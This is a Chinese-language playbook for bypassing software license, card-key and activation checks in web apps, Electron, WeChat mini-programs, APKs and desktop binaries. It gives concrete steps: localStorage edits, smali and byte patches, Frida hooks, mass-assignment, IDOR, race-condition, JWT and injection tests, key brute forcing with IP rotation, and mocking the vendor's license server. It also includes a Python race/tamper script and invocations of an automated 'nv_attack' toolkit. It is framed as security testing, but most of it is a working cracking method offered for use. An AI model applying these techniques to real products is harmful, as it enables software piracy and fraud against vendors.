# 卡密 / 激活码 / 授权验证绕过方法论（License / Card-Key / Activation Bypass）

## 0. 先判定校验位置（3 分钟）

1. 打开 DevTools → Network，填一个卡密提交：
   - **没有任何验证请求** → 前端/本地校验（A 类）→ §1；
   - **有 POST /api/... 请求** → 服务端校验（B 类）→ §2；
   - 两者都有 → 两侧都测，挑更弱的一环。
2. 前端关键字定位：`卡密 激活 授权 过期 试用 license activate vip premium expire member 兑换 绑定`。
3. 记录：接口 URL、方法、请求体字段名、响应里的状态字段名（success / vip / role / expireAt / status / code / msg）。

## 1. 本地校验（A 类：前端 JS / Electron / 小程序 / APK / 桌面程序）

### 1.1 Web / Electron 渲染层
- DevTools → Sources → 全局搜索关键字 → 在判断处下断点，看返回值结构。
- 改分支：条件跳转反转（`je`↔`jne`、`jz`↔`jnz`），或 Local Overrides 替换 JS。
- 改返回值：验证函数 return 前改成 `return true` / `{ ok: true, vip: true }`。
- 改本地状态（在 Console 跑，按 JS 实际读取的字段名调整）：

```js
localStorage.setItem("isVip", "true");
localStorage.setItem("vip", "true");
localStorage.setItem("vipExpire", "9999999999999");
```

  刷新后看是否解锁；把值改回去看是否失效，确认因果。
- 伪造验证接口：Local Overrides / Service Worker / 代理工具，让 `/api/*verify*` 返回 200 成功 JSON，再刷新。
- Electron：`npx asar extract resources/app.asar app` → 在 `dist/*.js` 搜关键字 → 改完 `npx asar pack app app.asar`（先备份）。

### 1.2 小程序
- `wxapkg` 解包（wxapkg / unveilr）→ 微信开发者工具导入 → 在验证处断点、改 Page data。
- Hook `wx.request` 拦截验证请求、改响应。

### 1.3 移动端 APK / IPA
- APK：`apktool d app.apk` + `jadx-gui app.apk`；搜关键字定位，smali 改 `const/4 v0, 0x1` 或改跳转；`apktool b` 重打包，`zipalign -p 4` + `apksigner sign`。
- Frida：`Java.perform(() => { const C = Java.use("com.xxx.Verify"); C.check.implementation = () => true; })`。

### 1.4 桌面原生程序
- IDA / x64dbg：字符串搜索 → xref → 动态断点 → 改跳转或返回值（EAX=1）。
- 找本地 license 文件（注册表 / ProgramData / AppData / config）：改 `expire` / `activated` / `v2` 状态字段。

判据（A 类）：重载/重启/新窗口后功能仍解锁，且改动恢复后失效。

## 2. 服务端校验（B 类：卡密 / 激活 / 兑换 / 登录接口）

### 2.1 找接口与字段
- 抓包：`POST /api/card/verify {"card":"XXXX-XXXX-XXXX"}`、`/api/activate`、`/api/redeem`、`/api/license/check`。
- JS 提取：`grep -oE '"/api/[^"]+"' app.js | sort -u`。

### 2.2 测试矩阵（按顺序，记录请求/响应差异）

1. **参数篡改 / 批量赋值**：请求体加或改 `{"isVip":true,"vip":true,"role":"admin","level":999,"expireAt":9999999999999,"status":1,"count":1,"limit":999}`，或 `"cardType":"trial"` → `"forever"`。
2. **方法 / 内容类型切换**：POST→GET/PUT/PATCH/DELETE、`_method=PUT`；JSON→form/XML/multipart 看校验差异。
3. **越权（IDOR）**：改 `cardId` / `userId` / `orderId` / `activateId`（±1、遍历），看能否读他人卡密状态或直接激活。
4. **重放 + 竞态**：同一卡密并发 20 次兑换（asyncio / HTTP2 多流），看是否多次加时长或多订单；旧响应/旧 token 重放。
5. **响应篡改**：把响应里 `code/success` 改 true、`vip` false→true，看前端是否直接放行（说明信任响应）。
6. **令牌**：JWT `alg:none`、弱 HS256 密钥（`hashcat -m 16500`）、改 payload `role/vip/exp`；Cookie 的 `vip=` 等字段改值后回放。
7. **注入**：卡密参数 `' OR '1'='1`（SQL）、NoSQL `{"$ne":null}`；报错回显直接进 SQLi 流程。
8. **卡密爆破**：按格式（前缀、长度、分段）构造字典，对比「卡密不存在」vs「卡密已失效」的返回差异；限速用 X-Forwarded-For 轮换或代理池。
9. **跳过激活步骤**：不调 verify，直接请求激活后的功能接口，看是否有 allowlist。
10. **超时/失败分支**：让验证请求超时或返回 500，看前端是否 fail-open。

### 2.3 判据（B 类）

- 响应里 `role/vip/expire` 变 true；返回非 401/403 并可访问付费资源或管理接口；
- 同一卡密多次兑换成功（竞态）；篡改响应后前端放行；跳过 verify 直接可用。

## 3. 常见字段速查

| 位置 | 常见字段名 |
|---|---|
| 验证请求 | card / cardKey / key / code / license / licenseKey / redeemCode / cdkey |
| 状态字段 | is_vip / isVip / vip / level / role / expire_at / expireTime / status / valid |
| 记录 ID | card_id / cardId / order_id / user_id / uid |
| 令牌 | token / access_token / session / auth / cookie |

## 4. 快速并发/重放骨架（Python）

```python
import asyncio, aiohttp, json

URL = "http://TARGET/api/card/verify"
CARD = "XXXX-XXXX-XXXX"

async def one(s, body):
    async with s.post(URL, json=body) as r:
        return r.status, await r.text()

async def main():
    body = {"card": CARD}
    async with aiohttp.ClientSession() as s:
        # 参数篡改
        for extra in ({"isVip": True}, {"role": "admin"}, {"expireAt": 9999999999999}):
            st, tx = await one(s, {**body, **extra})
            print("tamper", extra, st, tx[:200])
        # 19 并发重放（竞态）
        res = await asyncio.gather(*[one(s, body) for _ in range(20)])
        print("race", [(st, tx[:80]) for st, tx in res])

asyncio.run(main())
```

## 5. 取证

每步保留请求/响应证据；结果写 `RESULT_DIR/findings.jsonl`；按 A/B 类分别给命中判据。


## 6. 专用工具（v2.31.0）

- 服务端卡密接口一键测试：`nv_attack tool=cardkey args=["http://target/api/card/verify","--field","card","--card","TEST-0000-0000-0000","--concurrency","20","--enum-count","50","--json"]`
  - 覆盖：9 组批量赋值/参数篡改（isVip/vip/role/level/expireAt/status/count/limit/cardType）、5 种方法/Content-Type、20 并发竞态、50 次格式枚举（--pattern/--charset）、可选 `--idor-field userId`。
- 本地验证服务器 mock：`nv_attack tool=licmock args=["--out","mock-license.mjs","--port","8080","--path","/api/license/verify","--hosts","api.vendor.com","--json"]` → `node mock-license.mjs` + hosts `127.0.0.1 api.vendor.com`。
- 本地校验点定位：`nv_attack tool=liclocate args=["app.exe","--json"]` 或 `args=["sources/","--type","smali","--json"]`（扫描 card/license/vip/过期等关键字，给 smali 跳转反转 / const/4 0x0→0x1 / JS return true / PE offset 提示）。
- 机器码：`nv_attack tool=hwid args=["--json"]`；读缓存 `--read-license C:\P\license.json`；改字段 `--write-license ... --field trialExpired --value false`；`--fake-mac 00:11:22:33:44:55`。
- 序列号格式/校验位：`nv_attack tool=serial args=["--analyze","ABCD-1234-5678,ABCD-1234-5679","--gen-prefix","ABCD","--len","4","--check","sum10","--count","20","--json"]`。
- 桌面 patch：`nv_attack tool=strings args=["app.exe","--kw"]` → `nv_attack tool=liclocate args=["app.exe","--json"]` → `nv_attack tool=patch args=["app.exe","--offset","0x12345","--expect","74 0E","--bytes","EB 0E","--out","app.patched.exe"]`。
- APK：`nv_attack tool=liclocate args=["smali/","--type","smali","--json"]` → 改 smali → `nv_attack tool=apkrepack args=["app.apk","--dry-run"]`。


## 7. 最高可用级工具链（v2.32.0）

- 全链路：`nv_attack tool=licflow args=["https://target/page","--json"]`（自动抓页面+JS → 找接口与字段 → 调 cardkey）
- cardkey 扩展参数：`--after-url https://target/vip`（跳过验证）、`--discover`、`--delay-ms 500`、`--xff-rotate`；自动检测 fail-open（malformed-json/empty-body/missing-field）与限速（429/403）
- Electron：`nv_attack tool=electronlic args=["app.asar","--apply","--json"]`（解包→扫描→return true→pack）
- APK：`nv_attack tool=apklic args=["--smali-dir","app_src/smali","--apply","--json"]` 或 `args=["app.apk","--dry-run"]`
- 小程序：`nv_attack tool=wxpack args=["app.wxapkg","--json"]`
- HWID 自动扫描：`nv_attack tool=hwid args=["--auto-scan","--json"]`；`--scan-dir <dir>`
- mock HTTPS：`nv_attack tool=licmock args=["--out","mock.mjs","--https","--cert","cert.pem","--key","key.pem","--apply-hosts","--hosts","api.vendor.com"]`
- 序列号校验位验证：`nv_attack tool=serial args=["--verify","ABCD-1234-5678,ABCD-1234-5679","--check","luhn","--json"]`
